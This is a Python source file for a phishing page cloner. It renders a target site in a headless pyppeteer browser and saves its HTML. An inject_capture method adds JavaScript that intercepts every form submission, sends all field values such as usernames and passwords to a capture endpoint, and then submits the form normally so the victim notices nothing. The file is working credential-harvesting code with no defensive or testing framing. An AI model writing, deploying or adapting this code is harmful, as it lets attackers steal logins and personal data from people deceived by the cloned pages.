"""Clone pages using headless browser (pyppeteer)."""
import asyncio
import logging
from pyppeteer import launch

logger = logging.getLogger(__name__)

class DynamicPageCloner:
    def __init__(self, target_url: str, headless: bool = True, viewport: dict = None):
        self.target_url = target_url
        self.headless = headless
        self.viewport = viewport or {'width': 1280, 'height': 800}

    async def clone(self) -> str:
        browser = await launch(headless=self.headless, args=['--no-sandbox'])
        page = await browser.newPage()
        await page.setViewport(self.viewport)
        await page.goto(self.target_url, waitUntil='networkidle2')
        html = await page.content()
        await browser.close()
        return html

    async def inject_capture(self, html: str, capture_endpoint: str = '/__capture') -> str:
        injection = f"""
        <script>
        (function() {{
            function captureForm(form) {{
                form.addEventListener('submit', function(e) {{
                    e.preventDefault();
                    var data = new FormData(form);
                    var obj = {{}};
                    for (var [key, val] of data.entries()) obj[key] = val;
                    fetch('{capture_endpoint}', {{
                        method: 'POST',
                        body: JSON.stringify(obj),
                        headers: {{'Content-Type': 'application/json'}}
                    }}).then(function() {{
                        form.submit();
                    }});
                }});
            }}
            var forms = document.querySelectorAll('form');
            forms.forEach(captureForm);
        }})();
        </script>
        """
        return html.replace('</body>', injection + '</body>')
